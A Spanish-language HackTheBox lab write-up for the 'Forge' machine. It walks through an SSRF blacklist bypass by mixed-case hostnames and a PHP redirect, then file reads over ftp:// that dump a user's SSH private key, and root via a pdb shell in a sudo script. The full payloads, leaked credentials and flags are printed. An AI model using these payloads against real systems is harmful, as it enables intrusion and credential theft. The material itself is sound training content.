+++
draft = false
date = 2026-12-20T15:00:00Z
title = "Forge Machine - HackTheBox"
kind = "machine"
os = "Linux"
difficulty = "Medium"
description = "Writeup de Forge (HTB, Medium): SSRF en la subida remota de imágenes con bypass de blacklist por mayúsculas para pivotar al admin interno, lectura de archivos vía FTP (clave SSH) y escalada a root abusando de pdb en un script ejecutado con sudo."
slug = "forge"
authors = []
tags = ["SSRF", "FTP", "Sudo", "PDB"]
categories = []
externalLink = ""
series = ["HackTheBox Writeups"]
+++

# Introducción


Forge es una máquina Linux de dificultad media cuyo punto de entrada es una funcionalidad de subida remota de imágenes vulnerable a SSRF. El filtro de dominios (`blacklist`) puede evadirse alternando mayúsculas y minúsculas, lo que permite alcanzar un panel de administración interno restringido a `localhost`. Desde ese panel se filtran credenciales de un servicio FTP interno que, combinadas con el soporte no documentado de ese mismo protocolo en el endpoint de subida, permiten leer archivos arbitrarios del sistema —incluida la clave SSH privada de un usuario— y obtener así acceso inicial. La escalada de privilegios se logra abusando de un script ejecutable con `sudo` que, ante una excepción no controlada, abre el depurador interactivo `pdb`, desde el cual se obtiene una shell como `root`.

# Enumeración

## Enumeración Nmap

Se realiza un escaneo de puertos abiertos:

```bash
sudo nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.129.101.180 -oG allPorts
```

El resultado del escaneo revela únicamente dos puertos abiertos, correspondientes al 22 y al 80. A continuación se realiza un escaneo de versiones y servicios sobre ambos puertos:

```bash
nmap -p22,80 -sCV 10.129.101.180 -oN portServices
```

```bash
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-16 15:20 -0500
Nmap scan report for 10.129.101.180
Host is up (0.15s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 4f:78:65:66:29:e4:87:6b:3c:cc:b4:3a:d2:57:20:ac (RSA)
|   256 79:df:3a:f1:fe:87:4a:57:b0:fd:4e:d0:54:c6:28:d9 (ECDSA)
|_  256 b0:58:11:40:6d:8c:bd:c5:72:aa:83:08:c5:51:fb:33 (ED25519)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-title: Did not follow redirect to http://forge.htb
|_http-server-header: Apache/2.4.41 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 12.13 seconds
```

Del resultado obtenemos los servicios que corren detrás de los puertos; además confirmamos que `apache` está activo en el puerto 80, y encontramos el dominio `forge.htb`, por lo que lo agregamos a nuestro `/etc/hosts`.

Para profundizar el análisis utilizaremos `whatweb`:

```bash
whatweb http://forge.htb
```

```bash
http://forge.htb [200 OK] Apache[2.4.41], Country[RESERVED][ZZ], HTML5, HTTPServer[Ubuntu Linux][Apache/2.4.41 (Ubuntu)], IP[10.129.101.180], Title[Gallery]
```

En el resultado no encontramos nada más relevante.

## Enumeración de subdominios

Para ampliar la superficie de ataque, realizamos una búsqueda de subdominios con `ffuf`:

```bash
ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -u http://forge.htb/ -H "Host: FUZZ.forge.htb" -fw 18

------------------------------------------------
 :: Method           : GET
 :: URL              : http://forge.htb/
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt
 :: Header           : Host: FUZZ.forge.htb
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
 :: Filter           : Response words: 18
________________________________________________

admin                   [Status: 200, Size: 27, Words: 4, Lines: 2, Duration: 160ms]
```

Encontramos el subdominio `admin.forge.htb`, el cual añadimos a nuestro `/etc/hosts`:

```bash
cat /etc/hosts | tail -n 1
10.129.101.180  forge.htb admin.forge.htb
```

## Enumeración HTTP

Al ingresar al dominio principal `forge.htb`, encontramos una página que muestra una galería con distintas imágenes.

<img alt="Captura de Forge Machine: Enumeración HTTP" width="1906" height="877" decoding="async" src="/images/Pasted image 20261220171630.png">

Además, esta cuenta con un apartado para subir una imagen, disponible en `/upload`.

<img alt="Captura de Forge Machine: Enumeración HTTP" width="1914" height="515" loading="lazy" decoding="async" src="/images/Pasted image 20261220171644.png">

Creamos un archivo de prueba para subirlo:

```bash
echo 'hola' > test.txt
```

Al interceptar la petición de subida con `Burpsuite`, obtenemos lo siguiente:

```http
POST /upload HTTP/1.1
Host: forge.htb
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Content-Type: multipart/form-data; boundary=----geckoformboundarybbf7c1df8d57da49f02f83de388ea4d2
Content-Length: 325
Origin: http://forge.htb
Connection: keep-alive
Referer: http://forge.htb/upload
Upgrade-Insecure-Requests: 1
Priority: u=0, i

------geckoformboundarybbf7c1df8d57da49f02f83de388ea4d2
Content-Disposition: form-data; name="file"; filename="test.txt"
Content-Type: text/plain

hola

------geckoformboundarybbf7c1df8d57da49f02f83de388ea4d2
Content-Disposition: form-data; name="local"

1
------geckoformboundarybbf7c1df8d57da49f02f83de388ea4d2--
```

Como respuesta de la web, obtenemos lo siguiente:

```html
<h1>
        <center>
            <strong>File uploaded successfully to the following url:</strong>
        </center>
    </h1>
    <h1>        
        <center>
            <strong><a href="http://forge.htb/uploads/tSkHRCbSKQyTGLIdVffX">http://forge.htb/uploads/tSkHRCbSKQyTGLIdVffX</strong>
        </center>
    </h1>
```

Esto confirma que el archivo se subió correctamente y nos entrega un enlace. Si lo consultamos con `curl`, obtenemos:

```bash
curl -s 'http://forge.htb/uploads/tSkHRCbSKQyTGLIdVffX'
hola
```

En cuanto al subdominio `admin.forge.htb`, al visitarlo nos encontramos con el siguiente mensaje:

```bash
Only localhost is allowed! 
```

Este mensaje aparece sin importar el recurso que consultemos, por lo que buscamos algún recurso cuya respuesta fuese diferente mediante un fuzzing con `ffuf`:

```bash
ffuf -u http://admin.forge.htb/FUZZ -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -mc all -fr 'Only localhost is allowed!'
________________________________________________

 :: Method           : GET
 :: URL              : http://admin.forge.htb/FUZZ
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: all
 :: Filter           : Regexp: Only localhost is allowed!
________________________________________________

static                  [Status: 301, Size: 319, Words: 20, Lines: 10, Duration: 153ms]
```

Encontramos el directorio `/static`, en el que existe un `directory listing`. Dentro de él aparecen dos directorios más, `/static/css` y `/static/js`; en este último encontramos un archivo llamado `main.js` con el siguiente contenido:

```javascript
function show_upload_local_file(argument) {
    var form_div = document.getElementById('form-div');
    form_div.innerHTML = `
        <form action="/upload" method="POST" enctype="multipart/form-data">
            <input type="file" name="file" class="file">
            <input name="local" type="hidden" value='1'>
            <br>
            <br>
            <button id="submit-local" type="submit" class="submit">Submit</button>
        </form>
        `;
}

function show_upload_remote_file(argument) {
    var form_div = document.getElementById('form-div');
    form_div.innerHTML = `
    <br><br>
        <form action="/upload" method="POST" enctype="application/x-www-form-urlencoded" >
            <input type="textbox" name="url" class="textbox">
            <input name="remote" type="hidden" value='1'>
            <br>
            <br>
            <button id="submit-remote" type="submit" class="submit">Submit</button>
        </form>
        `;
}
```

Esto revela que existe otra funcionalidad que permite subidas remotas cambiando el `Content-Type` a `application/x-www-form-urlencoded`.

Con esto, podríamos enviar la siguiente petición:

```http
POST /upload HTTP/1.1
Host: forge.htb
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Content-Type: application/x-www-form-urlencoded
Origin: http://forge.htb
Connection: keep-alive
Referer: http://forge.htb/upload
Upgrade-Insecure-Requests: 1
Content-Length: 31

url=http://127.0.0.1&remote=1
```

# Server Side Request Forgery

## Identificación del filtro de dominios

Como respuesta a la petición anterior, obtenemos que la URL se encuentra en una lista negra (`blacklist`), por lo que necesitamos una forma de evadir el bloqueo.

## Bypass de la blacklist

Una forma equivalente de escribir `127.0.0.1` es utilizando notación hexadecimal: `0x7F000001`. Si bien de esta manera eludimos el bloqueo, no podemos consultar el dominio ni el subdominio de esta forma, por lo que probamos con los siguientes parámetros:

```bash
url=http://forge.htb&remote=1
```

Sin embargo, también aparece bloqueado. Para eludir esto, podemos escribir el dominio alternando mayúsculas, es decir, `forge.htB`.

La web responde con una URL, como se muestra a continuación:

```html
    <center>
            <strong>File uploaded successfully to the following url:</strong>
        </center>
    </h1>
    <h1>        
        <center>
            <strong><a href="http://forge.htb/uploads/OCS8GvFQ7qw2J33aMX9E">http://forge.htb/uploads/OCS8GvFQ7qw2J33aMX9E</strong>
        </center>
    </h1>
</body>
</html>
```

Si consultamos el enlace con `curl`, vemos que nos muestra el código HTML de la página principal:

```bash
curl -s 'http://forge.htb/uploads/OCS8GvFQ7qw2J33aMX9E'                                                                                                                                  
<!DOCTYPE html>                                                                                                                                                                              
<html>                                                                                                                                                                                       
<head>                                                                                                                                                                                       
    <title>Gallery</title>
```

## Pivoteo hacia el panel administrativo

Aplicando el mismo bypass de mayúsculas para consultar el subdominio `admin.forge.htb`, obtenemos lo siguiente:

```bash
curl -s 'http://forge.htb/uploads/h0pryC38qQBN2Z4LfvAl'
```

```html
<!DOCTYPE html>
<html>
<head>
    <title>Admin Portal</title>
</head>
<body>
    <link rel="stylesheet" type="text/css" href="/static/css/main.css">
    <header>
            <nav>
                <h1 class=""><a href="/">Portal home</a></h1>
                <h1 class="align-right margin-right"><a href="/announcements">Announcements</a></h1>
                <h1 class="align-right"><a href="/upload">Upload image</a></h1>
            </nav>
    </header>
    <br><br><br><br>
    <br><br><br><br>
    <center><h1>Welcome Admins!</h1></center>
</body>
</html>
```

Encontramos un endpoint `/announcements`, cuyo contenido es el siguiente:

```html
<!DOCTYPE html>
<html>
<head>
    <title>Announcements</title>
</head>
<body>
    <link rel="stylesheet" type="text/css" href="/static/css/main.css">
    <link rel="stylesheet" type="text/css" href="/static/css/announcements.css">
    <header>
            <nav>
                <h1 class=""><a href="/">Portal home</a></h1>
                <h1 class="align-right margin-right"><a href="/announcements">Announcements</a></h1>
                <h1 class="align-right"><a href="/upload">Upload image</a></h1>
            </nav>
    </header>
    <br><br><br>
    <ul>
        <li>An internal ftp server has been setup with credentials as user:heightofsecurity123!</li>
        <li>The /upload endpoint now supports ftp, ftps, http and https protocols for uploading from url.</li>
        <li>The /upload endpoint has been configured for easy scripting of uploads, and for uploading an image, one can simply pass a url with ?u=&lt;url&gt;.</li>
    </ul>
</body>
</html>
```

### Método alternativo de bypass (redirección vía PHP)

Para bypassear la `blacklist` de otra forma, también podemos realizar una redirección levantando un servidor PHP. Primero creamos un `index.php` que apunte hacia donde queremos redirigir:

```php
<?php
header("Location: http://admin.forge.htb/announcements");
?>
```

Levantamos el servidor con el siguiente comando:

```bash
php -S 10.10.14.187:80
```

Y en el parámetro donde se produce el SSRF, apuntamos hacia nuestra IP (`http://10.10.14.187`): cuando la petición visite esa página, se ejecutará la redirección hacia `http://admin.forge.htb/announcements`.

De este modo encontramos las siguientes credenciales: `user:heightofsecurity123!`.

Además, el anuncio confirma que el endpoint `/upload` del subdominio `admin.forge.htb` soporta el protocolo FTP.

## Explotación del soporte FTP para lectura de archivos

Enviamos el siguiente payload al endpoint `/upload` de `forge.htb` para ver qué nos devuelve:

```bash
url=http://admin.forge.htB/upload?u=ftp://user:heightofsecurity123!@forge.htB&remote=1
```

Obteniendo lo siguiente:

```bash
curl -s 'http://forge.htb/uploads/q5IPJVcFTTpZE5FJ9Jkd'
drwxr-xr-x    3 1000     1000         4096 Aug 04  2021 snap
-rw-r-----    1 0        1000           33 Dec 20 01:45 user.txt
```

Esto parece corresponder al directorio `/home` de un usuario del sistema, por lo que intentamos apuntar hacia su `id_rsa`:

```bash
url=http://admin.forge.htB/upload?u=ftp://user:heightofsecurity123!@forge.htB/.ssh/id_rsa&remote=1
```

Obtenemos con éxito el `id_rsa`:

```bash
curl -s 'http://forge.htb/uploads/qp2l04vA0nCR2DRKfeAS'
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAABlwAAAAdzc2gtcn
NhAAAAAwEAAQAAAYEAnZIO+Qywfgnftqo5as+orHW/w1WbrG6i6B7Tv2PdQ09NixOmtHR3
rnxHouv4/l1pO2njPf5GbjVHAsMwJDXmDNjaqZfO9OYC7K7hr7FV6xlUWThwcKo0hIOVuE
...
```

## Acceso inicial por SSH

Como ya contábamos con las credenciales del usuario `user` (usadas para autenticarnos por FTP), probamos si el `id_rsa` pertenece a este mismo usuario:

```bash
ssh -i id_rsa user@forge.htb
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
Welcome to Ubuntu 20.04.3 LTS (GNU/Linux 5.4.0-81-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/advantage

  System information as of Sun 20 Dec 2026 02:01:56 AM UTC

  System load:           0.0
  Usage of /:            43.8% of 6.82GB
  Memory usage:          21%
  Swap usage:            0%
  Processes:             222
  Users logged in:       0
  IPv4 address for eth0: 10.129.103.55
  IPv6 address for eth0: dead:beef::a0de:adff:febc:c3f1


0 updates can be applied immediately.


The list of available updates is more than a week old.
To check for new updates run: sudo apt update

Last login: Fri Aug 20 01:32:18 2021 from 10.10.14.6
user@forge:~$
```

Con acceso a este usuario, podemos leer `user.txt` sin problema:

```bash
user@forge:~$ ls
snap  user.txt
user@forge:~$ cat user.txt 
b1be701078d5ce6967a7c366dd2e49f7
```

# Escalada de Privilegios

## Enumeración de permisos sudo

Al enumerar el sistema en busca de vías de escalada de privilegios, encontramos los siguientes permisos de `sudo`:

```bash
user@forge:~$ sudo -l
Matching Defaults entries for user on forge:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User user may run the following commands on forge:
    (ALL : ALL) NOPASSWD: /usr/bin/python3 /opt/remote-manage.py
```

## Análisis del script `remote-manage.py`

El contenido del script es el siguiente:

```python
#!/usr/bin/env python3
import socket
import random
import subprocess
import pdb

port = random.randint(1025, 65535)

try:
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    sock.bind(('127.0.0.1', port))
    sock.listen(1)
    print(f'Listening on localhost:{port}')
    (clientsock, addr) = sock.accept()
    clientsock.send(b'Enter the secret passsword: ')
    if clientsock.recv(1024).strip().decode() != 'secretadminpassword':
        clientsock.send(b'Wrong password!\n')
    else:
        clientsock.send(b'Welcome admin!\n')
        while True:
            clientsock.send(b'\nWhat do you wanna do: \n')
            clientsock.send(b'[1] View processes\n')
            clientsock.send(b'[2] View free memory\n')
            clientsock.send(b'[3] View listening sockets\n')
            clientsock.send(b'[4] Quit\n')
            option = int(clientsock.recv(1024).strip())
            if option == 1:
                clientsock.send(subprocess.getoutput('ps aux').encode())
            elif option == 2:
                clientsock.send(subprocess.getoutput('df').encode())
            elif option == 3:
                clientsock.send(subprocess.getoutput('ss -lnt').encode())
            elif option == 4:
                clientsock.send(b'Bye\n')
                break
except Exception as e:
    print(e)
    pdb.post_mortem(e.__traceback__)
finally:
    quit()
```

El script inicia un servicio TCP en `localhost` utilizando un puerto aleatorio y solicita una contraseña para permitir el acceso a un menú de administración. Si la autenticación es correcta, permite consultar información del sistema, como los procesos activos, el espacio en disco y los puertos en escucha.

El punto crítico está en el manejo de excepciones:

```python
except Exception as e:
    print(e)
    pdb.post_mortem(e.__traceback__)
```

La función `pdb.post_mortem()` inicia el depurador interactivo de Python cuando ocurre una excepción. Esto representa un riesgo de seguridad, ya que el depurador permite inspeccionar variables y ejecutar instrucciones de Python dentro del contexto del proceso. Dado que el script puede ejecutarse mediante `sudo` con privilegios de `root`, una excepción que active el depurador puede convertirse en una vía directa de ejecución de comandos con dichos privilegios.

## Explotación de `pdb.post_mortem()`

Para explotar esta falla de diseño, primero ejecutamos el script con `sudo`:

```bash
user@forge:~$ sudo /usr/bin/python3 /opt/remote-manage.py
Listening on localhost:63752
```

Desde otra consola nos conectamos al puerto que se abrió, y utilizamos la contraseña `secretadminpassword`, visible en el propio script:

```bash
nc localhost 63752
Enter the secret passsword: secretadminpassword
Welcome admin!

What do you wanna do: 
[1] View processes
[2] View free memory
[3] View listening sockets
[4] Quit
```

Si en lugar de un valor válido enviamos una cadena de texto arbitraria, vemos que en la consola donde se ejecuta el script aparece el error correspondiente y se abre `Pdb`:

```bash
What do you wanna do: 
[1] View processes
[2] View free memory
[3] View listening sockets
[4] Quit
dsssfsfd

-----------------------------------------------------------------

user@forge:~$ sudo /usr/bin/python3 /opt/remote-manage.py
Listening on localhost:63752
invalid literal for int() with base 10: b'dsssfsfd'
> /opt/remote-manage.py(27)<module>()
-> option = int(clientsock.recv(1024).strip())
(Pdb)
```

Desde ahí, importando la librería `os`, podemos ejecutar una consola `bash`, obtener acceso como `root` de forma directa y leer `root.txt`:

```bash
(Pdb) import os; os.system('/bin/bash');
root@forge:/home/user# id
uid=0(root) gid=0(root) groups=0(root)
root@forge:/home/user# cat /root/root.txt 
9bb7e5292e20d1c93e7f275a0b6836ec
```

# Conclusiones

En Forge, el punto de entrada es una funcionalidad de subida de imágenes vulnerable a SSRF: su filtro de dominios bloquea nombres exactos, pero puede evadirse alternando mayúsculas y minúsculas, lo que permite consultar un subdominio administrativo restringido a `localhost`. Dentro de ese panel se filtran credenciales FTP y la confirmación de que el mismo endpoint de subida acepta URLs con el esquema `ftp://`, lo que convierte el SSRF en un medio para leer archivos arbitrarios del sistema —primero `user.txt` y luego la clave SSH privada del usuario `user`— y obtener así acceso inicial por SSH.

La escalada a `root` aprovecha un script administrativo ejecutable con `sudo` que, ante una entrada inesperada, lanza una excepción no controlada y abre el depurador `pdb.post_mortem()`. Esta herramienta de depuración, pensada para diagnóstico, termina ejecutándose con los mismos privilegios que el script, por lo que basta con importar el módulo `os` desde su consola interactiva para obtener una shell como `root`.

En resumen, la máquina pone a prueba la detección de SSRF mediante bypasses de blacklist basados en mayúsculas, el abuso de protocolos no documentados (FTP) en una funcionalidad de subida remota, y el riesgo de dejar habilitado un depurador interactivo en código que se ejecuta con privilegios elevados.
